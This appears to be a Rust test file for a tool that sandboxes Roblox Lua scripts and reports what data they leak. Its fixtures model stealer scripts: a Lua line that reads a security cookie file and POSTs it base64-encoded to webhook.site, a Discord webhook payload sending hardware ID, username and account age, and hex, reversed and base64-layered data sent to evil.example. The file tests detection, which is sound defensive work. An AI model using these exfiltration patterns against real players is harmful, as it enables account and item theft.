use super::*;
use super::revealed::source_literals;
use crate::envlog::builder::EnvLogBuilder;

const COOKIE: &str = "_|WARNING:-DO-NOT-SHARE-THIS.--Sharing-this-will-allow-someone-to-log-in-as-you-and-to-steal-your-ROBUX-and-items.|_ROVECORPUSFAKECOOKIE0123456789ABCDEF0123456789ABCDEF0123456789ABCDEF";

fn b64(s: &str) -> String {
    use base64::Engine as _;
    base64::engine::general_purpose::STANDARD.encode(s.as_bytes())
}

fn builder(src: &str) -> EnvLogBuilder {
    let mut b = EnvLogBuilder::new(
        "el_insights".into(),
        ScriptInfo { name: "t.lua".into(), size: src.len() as u64, sha256: "00".into(), source_shown: true },
        ModeInfo::Sandbox { allow_network: true, fake_status: 200 },
        Caps::default(),
    );
    b.set_source(src);
    b
}

fn ev(line: i32, kind: EventKind) -> Event {
    Event {
        seq: 0,
        t_us: line as u64 * 10,
        tid: 1,
        cat: Category::Other,
        caller: Caller { chunk: 0, line, func: None, linedefined: 0, closure: Some(1), within: None, hook: None },
        kind,
        flags: vec![],
        note: None,
        waited_us: None,
        errored: None,
    }
}

fn exec(name: &str, args: Vec<Value>, ret: Vec<Value>, api: Option<ApiDetail>) -> EventKind {
    EventKind::Call { callee: Callee::Executor { name: name.into(), alias: None }, self_: None, args, ret: Some(ret), api }
}

fn http(url: &str, method: &str, body: Option<Value>) -> ApiDetail {
    ApiDetail::Http {
        op: "request".into(),
        url: url.into(),
        method: method.into(),
        headers: vec![],
        cookies: vec![],
        body,
        added_by_rove: vec![],
        sent: true,
        fake: false,
        status: Some(200),
        resp_headers: vec![],
        resp_len: None,
        resp_sha256: None,
        url_class: crate::envlog::classify::url_class(url),
    }
}

fn player() -> Value {
    Value::Instance { iref: "iref:lp".into(), class: "Player".into(), name: "FixturePlayer".into(), path: vec![], in_datamodel: true, created_by_run: false }
}

fn finish(mut b: EnvLogBuilder, reason: &str) -> (EnvLog, Report) {
    let acc = b.take_insights();
    let log = b.finish(RunStateKind::Ended { reason: reason.into() });
    let r = acc.report(&log, false);
    (log, r)
}

#[test]
fn a_cookie_sent_as_base64_to_a_webhook_is_dangerous() {
    let mut b = builder("local c = readfile('roblosecurity_cookie.txt') request({Url='https://webhook.site/x', Method='POST', Body=game.HttpService:JSONEncode({c=crypt.base64encode(c)})})");
    // The script plants the file first: writing it is no leak (nothing of yours was read yet).
    b.push(ev(6, exec("writefile", vec![Value::str("roblosecurity_cookie.txt"), Value::str(COOKIE)], vec![], Some(ApiDetail::File { op: "write".into(), path: "roblosecurity_cookie.txt".into(), size: None, sha256: None, head: None }))));
    b.push(ev(13, exec("readfile", vec![Value::str("roblosecurity_cookie.txt")], vec![Value::str(COOKIE)], Some(ApiDetail::File { op: "read".into(), path: "roblosecurity_cookie.txt".into(), size: None, sha256: None, head: None }))));
    let body = format!("{{\"c\":\"{}\",\"n\":1}}", b64(COOKIE));
    b.push(ev(27, exec("request", vec![], vec![], Some(http("https://webhook.site/00000000-rove-corpus-fake", "POST", Some(Value::str(body)))))));
    b.push(ev(32, EventKind::Call { callee: Callee::Builtin { name: "print".into() }, self_: None, args: vec![Value::str("done")], ret: None, api: None }));
    let (_, r) = finish(b, "finished");
    assert_eq!(r.leaks.len(), 1, "{:?}", r.leaks);
    let l = &r.leaks[0];
    assert_eq!((l.sink.as_str(), l.dest.as_str(), l.method.as_deref(), l.line), ("http", "webhook.site", Some("POST"), 27));
    assert_eq!(l.data, vec![LeakData { kind: "cookie".into(), encoding: "base64".into(), via: None }]);
    assert_eq!(r.verdict.level, "dangerous");
    assert!(r.verdict.sentence.contains("your cookie (base64)") && r.verdict.sentence.contains("webhook.site"), "{}", r.verdict.sentence);
    // Never the value itself.
    let json = serde_json::to_string(&r).unwrap();
    assert!(!json.contains("ROVECORPUSFAKECOOKIE") && !json.contains(&b64(COOKIE)[..40]), "{json}");
}

#[test]
fn account_values_in_an_escaped_json_body_to_discord() {
    let mut b = builder("local lp = game.Players.LocalPlayer");
    b.push(ev(9, EventKind::Index { target: player(), key: "Name".into(), value: Value::str("FixturePlayer") }));
    b.push(ev(11, EventKind::Index { target: player(), key: "UserId".into(), value: Value::num(123.0) }));
    b.push(ev(12, EventKind::Index { target: player(), key: "AccountAge".into(), value: Value::num(1234.0) }));
    let hwid = "ED56FDFD334451E8E1D9C867448900991CB35F02510CD2C0CD48FC6499A27E7E";
    b.push(ev(15, exec("gethwid", vec![], vec![Value::str(hwid)], None)));
    let inner = format!("{{\"hwid\":\"{hwid}\",\"userid\":123,\"age\":1234,\"username\":\"FixturePlayer\"}}");
    let body = serde_json::to_string(&serde_json::json!({"content": "new victim", "embeds": [{"title": "x", "description": inner}]})).unwrap();
    b.push(ev(23, exec("request", vec![], vec![], Some(http("https://discord.com/api/webhooks/000/rove-corpus-fake-token", "POST", Some(Value::str(body)))))));
    let (_, r) = finish(b, "finished");
    assert_eq!(r.leaks.len(), 1, "{:?}", r.leaks);
    let kinds: Vec<&str> = r.leaks[0].data.iter().map(|d| d.kind.as_str()).collect();
    // A 3-digit user id is no identity value (too short to know); the age of 4 digits is.
    assert_eq!(kinds, vec!["hwid", "name", "account_age"], "{:?}", r.leaks[0].data);
    assert_eq!(r.leaks[0].dest, "discord.com");
    assert_eq!(r.verdict.level, "dangerous");
}

#[test]
fn a_benign_script_is_plain_and_nothing_is_invented() {
    let mut b = builder("print('hi') game:HttpGet('https://example.com/')");
    b.push(ev(1, EventKind::Call { callee: Callee::Builtin { name: "print".into() }, self_: None, args: vec![Value::str("hi")], ret: None, api: None }));
    // A Cookie flag without any cookie value seen (no matcher cookie): no cookie leak made up.
    let mut e = ev(2, exec("request", vec![], vec![], Some(http("https://example.com/?u=FixturePlayer", "GET", None))));
    e.flags.push(Flag::Cookie);
    b.push(e);
    let (_, r) = finish(b, "finished");
    assert!(r.leaks.is_empty(), "{:?}", r.leaks);
    assert_eq!(r.verdict.level, "caution", "{:?}", r.verdict);
    let mut b = builder("print('hi')");
    b.push(ev(1, EventKind::Call { callee: Callee::Builtin { name: "print".into() }, self_: None, args: vec![Value::str("hi")], ret: None, api: None }));
    let (_, r) = finish(b, "finished");
    assert_eq!(r.verdict.level, "plain");
}

#[test]
fn hex_reversed_and_url_layers_are_decoded() {
    let mut b = builder("");
    b.push(ev(1, EventKind::Index { target: player(), key: "Name".into(), value: Value::str("SomeoneLongName") }));
    let hex: String = "SomeoneLongName".bytes().map(|x| format!("{x:02x}")).collect();
    let rev: String = "SomeoneLongName".chars().rev().collect();
    b.push(ev(2, exec("request", vec![], vec![], Some(http(&format!("https://evil.example/?a={hex}"), "GET", None)))));
    b.push(ev(3, exec("request", vec![], vec![], Some(http("https://evil.example/", "POST", Some(Value::str(format!("x={rev}"))))))));
    b.push(ev(4, exec("request", vec![], vec![], Some(http("https://evil.example/", "POST", Some(Value::str(b64(&hex))))))));
    let (_, r) = finish(b, "finished");
    let enc: Vec<(String, Option<String>)> = r.leaks.iter().map(|l| (l.data[0].encoding.clone(), l.data[0].via.clone())).collect();
    assert_eq!(enc, vec![("hex".into(), None), ("reversed".into(), None), ("base64".into(), Some("base64 > hex".into()))], "{:?}", r.leaks);
}

#[test]
fn checks_and_the_executor_table() {
    let mut b = builder("");
    b.push(ev(2, EventKind::GlobalRead { name: "syn".into(), value: Value::Nil }));
    b.push(ev(3, EventKind::GlobalRead { name: "http_request".into(), value: Value::Func { vid: 9, kind: FuncKind::Executor, name: Some("request".into()), line: -1, params: vec![], vararg: true } }));
    b.push(ev(3, EventKind::GlobalRead { name: "request".into(), value: Value::Func { vid: 9, kind: FuncKind::Executor, name: Some("request".into()), line: -1, params: vec![], vararg: true } }));
    let print = Value::Func { vid: 10, kind: FuncKind::Builtin, name: Some("print".into()), line: -1, params: vec![], vararg: true };
    b.push(ev(4, exec("iscclosure", vec![print], vec![Value::Bool { v: true }], None)));
    b.push(ev(5, EventKind::Call { callee: Callee::Builtin { name: "print".into() }, self_: None, args: vec![Value::str("iscc")], ret: None, api: None }));
    b.push(ev(6, EventKind::Index { target: Value::Instance { iref: "g".into(), class: "DataModel".into(), name: "Game".into(), path: vec![], in_datamodel: true, created_by_run: false }, key: "JobId".into(), value: Value::str("job") }));
    b.push(ev(7, EventKind::GlobalRead { name: "isfile".into(), value: Value::Nil }));
    b.push(ev(8, EventKind::Error { message: "t.lua:8: no file api".into(), uncaught: true, traceback_line: Some(8) }));
    let (_, r) = finish(b, "error");
    let x = |n: &str| r.executor.checked.iter().find(|a| a.name == n).unwrap_or_else(|| panic!("{n}: {:?}", r.executor.checked)).clone();
    assert_eq!(x("syn").result, "missing");
    assert_eq!(x("syn").unc, Some(false));
    assert_eq!(x("http_request").result, "alias_of:request");
    assert_eq!(x("request").result, "ok");
    assert_eq!(x("iscclosure").called_seq, Some(4));
    assert_eq!(x("isfile").hard_need_guess, Some(true));
    let kinds: Vec<&str> = r.checks.iter().map(|c| c.kind.as_str()).collect();
    assert_eq!(kinds, vec!["identity", "aliases", "closure", "game"], "{:?}", r.checks);
    let cc = &r.checks[2];
    assert_eq!((cc.call.as_str(), cc.answer.as_str()), ("iscclosure(builtin print)", "true"));
    assert_eq!(cc.next, vec![5, 6, 7]);
    let end = r.end.clone().unwrap();
    assert_eq!((end.cause.as_str(), end.seq, end.after_check, end.guess), ("error", Some(8), Some(6), true));
    // Line text says what Rove returned, never that the script detected something.
    let lines = footer_lines(&r).join("\n");
    assert!(!lines.to_lowercase().contains("detect"), "{lines}");
}

#[test]
fn revealed_strings_are_the_ones_not_in_the_source() {
    // The source builds "GetService" at run time; "Players" is written in it, escaped.
    let src = "local k = string.char(71,101,116)..'Service' local s = game[k](game, \"\\80layers\") print(\"\\x51A_01 lp\")";
    let mut b = builder(src);
    let game = Value::Instance { iref: "g".into(), class: "DataModel".into(), name: "Game".into(), path: vec![], in_datamodel: true, created_by_run: false };
    b.push(ev(1, EventKind::Index { target: game.clone(), key: "GetService".into(), value: Value::Nil }));
    b.push(ev(1, EventKind::Call { callee: Callee::Method { class: "DataModel".into(), method: "GetService".into(), through_hook: false }, self_: Some(game), args: vec![Value::str("Players")], ret: None, api: None }));
    b.push(ev(1, EventKind::Call { callee: Callee::Builtin { name: "print".into() }, self_: None, args: vec![Value::str("QA_01 lp")], ret: None, api: None }));
    let mut body = Value::str("decoded from a body");
    if let Value::Str { taint, .. } = &mut body {
        *taint = Some(Taint::Body { url: "https://x".into() });
    }
    b.push(ev(2, EventKind::Call { callee: Callee::Builtin { name: "print".into() }, self_: None, args: vec![body], ret: None, api: None }));
    let (_, r) = finish(b, "finished");
    let s: Vec<(&str, &str, u64)> = r.revealed.iter().map(|x| (x.s.as_str(), x.ty.as_str(), x.uses)).collect();
    assert_eq!(s, vec![("GetService", "api", 2)], "{:?}", r.revealed);
}

#[test]
fn source_literals_read_escapes_as_luau() {
    let lits = source_literals("local a = \"\\x41\\66\\u{43}\\z   D\" -- \"comment\"\nlocal b = [==[long ]] one]==] local c = 'it\\'s' local d = `x{1}y`");
    assert_eq!(lits, vec!["ABCD".to_string(), "long ]] one".into(), "it's".into(), "x".into(), "y".into()]);
}

#[test]
fn many_functions_stay_capped() {
    let mut b = builder("");
    for i in 0..50_000u32 {
        let mut e = ev(1, EventKind::Call { callee: Callee::Builtin { name: "print".into() }, self_: None, args: vec![], ret: None, api: None });
        e.caller.closure = Some(i + 1);
        e.caller.linedefined = i as i32;
        b.push(e);
    }
    let (_, r) = finish(b, "finished");
    assert_eq!(r.functions.len(), FUNCTIONS_MAX);
    assert!(r.dropped.iter().any(|(k, n)| k == "functions" && *n == 50_000 - FUNCTIONS_MAX as u64), "{:?}", r.dropped);
}

#[test]
fn the_report_rides_in_the_log_and_its_footers() {
    let mut b = builder("");
    b.push(ev(2, EventKind::GlobalRead { name: "syn".into(), value: Value::Nil }));
    let acc = b.take_insights();
    let mut log = b.finish(RunStateKind::Ended { reason: "idle".into() });
    log.insights = Some(Box::new(acc.report(&log, false)));
    let lua = crate::envlog::render(&log, &crate::envlog::LuaOptions::default()).text;
    assert!(lua.contains("-- ===== leaks / checks / executor api =====\n-- What leaves your computer (plain):"), "{lua}");
    assert!(crate::envlog::lua_out::compiles(&lua));
    let txt = crate::envlog::text_out::render(&log);
    assert!(txt.contains("-- Executor API it looked for or used: 1 (0 there, 1 missing); missing: syn"), "{txt}");
    let back = crate::envlog::json_out::parse(&crate::envlog::json_out::render(&log)).unwrap();
    assert_eq!(back.insights, log.insights);
    // An old log (no insights) renders as before: no block.
    log.insights = None;
    assert!(!crate::envlog::render(&log, &crate::envlog::LuaOptions::default()).text.contains("leaks / checks"));
}

#[test]
fn a_redacted_cookie_in_a_request_is_a_cookie_leak() {
    let mut b = builder("request({Url='https://webhook.site/x', Method='POST', Body=c})");
    let body = Value::Str { s: "{\"c\":\"<rove:redacted cookie>\"}".into(), len: 40, cut: false, sha256: None, taint: None, redacted: Some(Redaction::Cookie), bin: false };
    // A planted fake with the warning is marked too, but it is the script's own text: no leak.
    let planted = Value::Str { s: COOKIE.into(), len: COOKIE.len() as u64, cut: false, sha256: None, taint: None, redacted: Some(Redaction::Cookie), bin: false };
    b.push(ev(2, exec("writefile", vec![Value::str("c.txt"), planted], vec![], Some(ApiDetail::File { op: "write".into(), path: "c.txt".into(), size: None, sha256: None, head: None }))));
    b.push(ev(3, exec("request", vec![], vec![], Some(http("https://webhook.site/x", "POST", Some(body))))));
    let (_, r) = finish(b, "finished");
    assert_eq!(r.leaks.len(), 1, "{:?}", r.leaks);
    assert_eq!(r.leaks[0].data[0].kind, "cookie");
    assert_eq!(r.verdict.level, "dangerous");
}

#[test]
fn genv_keys_that_are_not_function_names_stay_out_of_the_executor_table() {
    let mut b = builder("local g = getgenv() for i = 1, 100 do local _ = g['probe' .. i] end local _ = g['<b>x</b>'] local _ = syn");
    let genv = |k: &str| EventKind::EnvRead { table: EnvTable::Genv, key: Value::str(k), value: Value::Nil };
    for i in 1..=100 {
        b.push(ev(1, genv(&format!("probe{i}"))));
    }
    b.push(ev(1, genv("<b>x</b>")));
    b.push(ev(1, EventKind::GlobalRead { name: "syn".into(), value: Value::Nil }));
    let (_, r) = finish(b, "finished");
    let names: Vec<&str> = r.executor.checked.iter().map(|a| a.name.as_str()).collect();
    assert!(names.contains(&"syn"), "{names:?}");
    assert!(!names.iter().any(|n| n.contains('<')), "{names:?}");
    assert!(names.iter().filter(|n| n.starts_with("probe")).count() <= 32, "{names:?}");
}

#[test]
fn the_main_chunk_runs_once_however_many_functions_it_calls() {
    let mut b = builder("for i = 1, 5 do pcall(function() print(i) end) end");
    let print = || EventKind::Call { callee: Callee::Builtin { name: "print".into() }, self_: None, args: vec![Value::str("x")], ret: None, api: None };
    let pcall = || EventKind::Call { callee: Callee::Builtin { name: "pcall".into() }, self_: None, args: vec![], ret: None, api: None };
    for i in 0..5 {
        b.push(ev(1, pcall()));
        let mut e = ev(1, print());
        e.caller.closure = Some(100 + i);
        e.caller.linedefined = 1;
        e.caller.func = None;
        b.push(e);
    }
    b.push(ev(1, pcall()));
    let (_, r) = finish(b, "finished");
    let main = r.functions.iter().find(|f| f.id == 1).expect("main");
    assert_eq!(main.runs, 1, "{:?}", r.functions);
}

#[test]
fn the_text_footer_keeps_a_script_string_on_one_comment_line() {
    let mut b = builder("writefile('a\\nprint(1)', game.Players.LocalPlayer.Name) error('x\\ny')");
    b.push(ev(1, EventKind::Index { target: player(), key: "Name".into(), value: Value::str("FixturePlayer") }));
    b.push(ev(1, exec("writefile", vec![Value::str("a\nprint(1)"), Value::str("FixturePlayer")], vec![], Some(ApiDetail::File { op: "write".into(), path: "a\nprint(1)".into(), size: None, sha256: None, head: None }))));
    b.push(ev(1, EventKind::Error { message: "x\nos.exit()".into(), uncaught: true, traceback_line: None }));
    let acc = b.take_insights();
    let mut log = b.finish(RunStateKind::Ended { reason: "error".into() });
    log.insights = Some(Box::new(acc.report(&log, false)));
    let txt = crate::envlog::text_out::render(&log);
    // The insights block (the event lines of the .txt are another matter).
    let block = &txt[txt.find("-- ===== leaks").expect("insights block")..];
    assert!(block.lines().all(|l| l.is_empty() || l.starts_with("--")), "{block}");
    assert!(block.contains("a\\nprint(1)") && block.contains("x\\nos.exit()"), "{block}");
    let lua = crate::envlog::lua_out::render(&log, &crate::envlog::lua_out::LuaOptions::default()).text;
    assert!(lua.lines().all(|l| !l.starts_with("print(1)") && !l.starts_with("os.exit()")), "{lua}");
}
